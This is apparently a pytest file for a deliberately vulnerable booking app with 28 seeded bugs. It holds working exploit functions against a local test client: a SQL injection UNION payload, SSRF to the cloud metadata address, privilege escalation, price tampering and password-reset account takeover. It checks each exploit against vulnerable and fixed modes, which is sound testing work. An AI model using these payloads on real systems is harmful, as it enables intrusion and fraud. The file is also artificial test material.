"""Every seeded bug is exploitable in vulnerable mode and blocked in fixed mode."""

import hashlib
import hmac

import pytest
from fastapi.testclient import TestClient

from target import bugs
from target.app import app
from target.identity import CONFIG
from target.store import (
    ATTACKER_EMAIL,
    DEPLOY_TOKEN,
    PASSWORD,
    SUPPLIER_SECRET,
    mailbox_key,
    persona_password,
    victim_email,
    world,
)

RESET_REQ, RESET_CONFIRM = "/api/v1/auth/password-reset/request", "/api/v1/auth/password-reset/confirm"
EMAIL, STEP_UP, ME = "/api/v1/agency/profile/email", "/api/v1/auth/step-up", "/api/v1/me"


@pytest.fixture
def client():
    with TestClient(app) as c:
        yield c


def deploy(c, mode, patched=()):
    r = c.post("/_deploy", headers={"x-deploy-token": DEPLOY_TOKEN},
               json={"version": "t", "mode": mode, "patched": list(patched), "reset": True})
    assert r.status_code == 200


def login(c, email, password=PASSWORD):
    r = c.post("/api/v1/auth/login", json={"email": email, "password": password})
    return r, ({"authorization": "Bearer " + r.json()["token"]} if r.status_code == 200 else {})


def H(c, who):
    return login(c, f"{who}@acme.test")[1]


def new_booking(c, h, pax=1, **extra):
    hold = c.post("/api/v1/holds", headers=h, json={"offer_id": 1, "nights": 1, "pax": pax})
    if hold.status_code != 200:
        return None
    r = c.post("/api/v1/bookings", headers=h,
               json={"hold_id": hold.json()["hold_id"], "customer_id": "C1", **extra})
    return r.json() if r.status_code == 200 else None


def paid_booking(c):
    h = H(c, "agent")
    b = new_booking(c, h)
    c.post(f"/api/v1/bookings/{b['id']}/pay", headers=h, json={"amount": b["total_amount"]})
    return b, h


# Each exploit returns True when the vulnerability is present.
def s01(c):  # agent of tenant 1 reads a tenant-2 booking
    return c.get("/api/v1/bookings/BK-2001", headers=H(c, "agent")).status_code == 200


def s02(c):
    return c.get("/api/v1/invoices/INV-2002", headers=H(c, "agent")).status_code == 200


def s03(c):
    h = H(c, "agent")
    r = c.patch("/api/v1/users/u2", headers=h, json={"role": "admin"})
    return r.status_code == 200 and r.json()["role"] == "admin"


def s04(c):
    r = c.get("/api/v1/admin/tenants/T2/users", headers=H(c, "sub"))
    return r.status_code == 200


def s05(c):
    b = new_booking(c, H(c, "agent"), total_amount=1.0)
    return b is not None and b["total_amount"] == 1.0


def s06(c):
    b = new_booking(c, H(c, "agent"), markup_pct=-90.0)
    return bool(b) and "supplier_cost" in b and b["total_amount"] < b["supplier_cost"]


def s07(c):
    h = H(c, "agent")
    r = c.post("/api/v1/holds", headers=h, json={"offer_id": 1, "nights": 1, "pax": -2})
    return r.status_code == 200 and r.json()["total_amount"] < 0


def s08(c):
    b, _ = paid_booking(c)
    a = H(c, "admin")
    c.post(f"/api/v1/bookings/{b['id']}/cancel", headers=a)
    r = c.post(f"/api/v1/bookings/{b['id']}/refunds", headers=a,
               json={"amount": b["total_amount"] * 10})
    return r.status_code == 200


def s09(c):
    b, _ = paid_booking(c)
    a = H(c, "admin")
    c.post(f"/api/v1/bookings/{b['id']}/cancel", headers=a)
    url = f"/api/v1/bookings/{b['id']}/refunds"
    c.post(url, headers=a, json={"amount": b["total_amount"]})
    return c.post(url, headers=a, json={"amount": b["total_amount"]}).status_code == 200


def s10(c):
    h = H(c, "agent")
    b = new_booking(c, h)
    return c.post(f"/api/v1/bookings/{b['id']}/ticket", headers=h).status_code == 200


def s11(c):
    b, _ = paid_booking(c)
    r = c.post(f"/api/v1/bookings/{b['id']}/refunds", headers=H(c, "admin"),
               json={"amount": 1.0})
    return r.status_code == 200


def s12(c):
    r = c.get("/api/v1/search", headers=H(c, "sub"),
              params={"city": "x' UNION SELECT id, note, note, 0, 0 FROM internal_notes--"})
    return r.status_code == 200 and "SYNTH-SUPPLIER-KEY" in r.text


def s13(c):
    r = c.post("/api/v1/suppliers/test-connection", headers=H(c, "admin"),
               json={"url": "http://169.254.169.254/latest/meta-data/"})
    return r.status_code == 200 and "SYNTH-METADATA" in r.text


def s14(c):
    r = c.post("/webhooks/supplier", json={"booking_id": "BK-1001", "supplier_status": "confirmed"})
    return r.status_code == 200


def s15(c):
    r = c.get("/api/v1/bookings/BK-1001", headers=H(c, "agent"))
    return "internal_margin" in r.json() or "dob" in r.json()["customer"]


def s16(c):
    return c.get("/api/v0/bookings/BK-1001").status_code == 200


def s17(c):
    return c.get("/internal/debug/config").status_code == 200


def s18(c):
    r = login(c, "nobody@acme.test")[0]
    return "unknown user" in r.text


def s19(c):
    h = H(c, "agent")
    c.post("/api/v1/auth/logout", headers=h)
    return c.get("/api/v1/me", headers=h).status_code == 200


def s20(c):
    r = c.get("/api/v1/invoices/garbage", headers=H(c, "agent"))
    return "Traceback" in r.text


# -- identity (target/identity.py). Victims are synthetic personas that own nothing.
def persona(c, email):
    return login(c, email, persona_password(email))[1]


def mail_token(c, address, kind):
    r = c.get("/_mail/messages", params={"address": address}, headers={"x-mailbox-key": mailbox_key(address)})
    return next((m["token"] for m in r.json()["messages"] if m["kind"] == kind), None)


def reset_token(c, address):
    c.post(RESET_REQ, json={"email": address})
    return mail_token(c, address, "password_reset")


def s21(c):  # the attacker's own reset token sets the victim's password
    token, victim = reset_token(c, ATTACKER_EMAIL), victim_email(1)
    c.post(RESET_CONFIRM, json={"email": victim, "token": token, "new_password": "Owned-by-attacker-1"})
    return login(c, victim, "Owned-by-attacker-1")[0].status_code == 200


def s22(c):  # a used reset token works a second time
    victim = victim_email(2)
    token = reset_token(c, victim)
    first = c.post(RESET_CONFIRM, json={"email": victim, "token": token, "new_password": "First-new-pass-1"})
    again = c.post(RESET_CONFIRM, json={"email": victim, "token": token, "new_password": "Second-new-pass-2"})
    return first.status_code == 200 and again.status_code == 200


def s23(c):  # a session alone (a copied cookie, say) changes the email: no fresh proof
    r = c.patch(EMAIL, headers=persona(c, victim_email(3)), json={"new_email": "new-s23@mail.test"})
    return r.status_code in (200, 202)


def s24(c):  # the email changes before the new address confirms it
    victim = victim_email(4)
    h = persona(c, victim)
    c.patch(EMAIL, headers=h,
            json={"new_email": "new-s24@mail.test", "current_password": persona_password(victim)})
    return c.get(ME, headers=h).json()["email"] == "new-s24@mail.test"


def s25(c):  # a session opened before a password reset still works after it
    victim = victim_email(5)
    h = persona(c, victim)
    token = reset_token(c, victim)
    c.post(RESET_CONFIRM, json={"email": victim, "token": token, "new_password": "After-reset-pass-5"})
    return c.get(ME, headers=h).status_code == 200


def s26(c):  # a reset token still works long after its lifetime
    victim = victim_email(6)
    token = reset_token(c, victim)
    world.clock_offset = CONFIG.reset_ttl + 60
    r = c.post(RESET_CONFIRM, json={"email": victim, "token": token, "new_password": "Late-reset-pass-6"})
    return r.status_code == 200


def s27(c):  # reset tokens are sequential: two of the attacker's own predict the victim's
    first, second = reset_token(c, ATTACKER_EMAIL), reset_token(c, ATTACKER_EMAIL)
    if not (first and second and first.isdigit() and second.isdigit() and int(second) == int(first) + 1):
        return False
    victim = victim_email(7)
    c.post(RESET_REQ, json={"email": victim})
    guess = f"{int(second) + 1:06d}"
    c.post(RESET_CONFIRM, json={"email": victim, "token": guess, "new_password": "Guessed-reset-pass-7"})
    return login(c, victim, "Guessed-reset-pass-7")[0].status_code == 200


def s28(c):  # step-up elevates the same session id instead of issuing a new one
    h = persona(c, victim_email(8))
    up = c.post(STEP_UP, headers=h, json={"password": persona_password(victim_email(8))})
    return up.status_code == 200 and c.get(ME, headers=h).status_code == 200


EXPLOITS = {f"S{i:02d}": globals()[f"s{i:02d}"] for i in range(1, 29)}


def test_every_bug_has_an_exploit():
    assert set(EXPLOITS) == set(bugs.BUG_IDS)


@pytest.mark.parametrize("bug", bugs.BUG_IDS)
def test_vulnerable_mode_is_exploitable(client, bug):
    deploy(client, "vulnerable")
    assert EXPLOITS[bug](client) is True


@pytest.mark.parametrize("bug", bugs.BUG_IDS)
def test_fixed_mode_blocks_exploit(client, bug):
    deploy(client, "fixed")
    assert EXPLOITS[bug](client) is False


@pytest.mark.parametrize("bug", bugs.BUG_IDS)
def test_each_exploit_needs_its_own_switch(client, bug):
    """Every other bug stays live, so no exploit succeeds through a different root cause."""
    deploy(client, "vulnerable", patched=[bug])
    assert EXPLOITS[bug](client) is False


def test_partial_patch_fixes_only_listed_bugs(client):
    deploy(client, "vulnerable", patched=["S01"])
    assert s01(client) is False and s02(client) is True


def test_signed_webhook_accepted_in_fixed_mode(client):
    deploy(client, "fixed")
    raw = b'{"booking_id": "BK-1001", "supplier_status": "failed"}'
    sig = hmac.new(SUPPLIER_SECRET, raw, hashlib.sha256).hexdigest()
    r = client.post("/webhooks/supplier", content=raw, headers={"x-supplier-signature": sig})
    assert r.status_code == 200


def test_fixed_mode_lockout_after_failures(client):
    deploy(client, "fixed")
    for _ in range(5):
        login(client, "agent@acme.test", "wrong")
    assert login(client, "agent@acme.test")[0].status_code == 429


def test_roles_and_happy_path_work_in_fixed_mode(client):
    deploy(client, "fixed")
    h = H(client, "agent")
    b = new_booking(client, h)
    assert b and b["status"] == "pending_payment"
    assert client.post(f"/api/v1/bookings/{b['id']}/pay", headers=h,
                       json={"amount": b["total_amount"]}).json()["status"] == "paid"
    assert client.post(f"/api/v1/bookings/{b['id']}/ticket", headers=h).status_code == 200
    assert client.post("/api/v1/holds", headers=H(client, "sub"),
                       json={"offer_id": 1}).status_code == 200
    assert client.get("/api/v1/users", headers=H(client, "agent")).status_code == 403


def test_version_endpoint_does_not_reveal_mode(client):
    deploy(client, "vulnerable")
    assert set(client.get("/_version").json()) == {"version"}
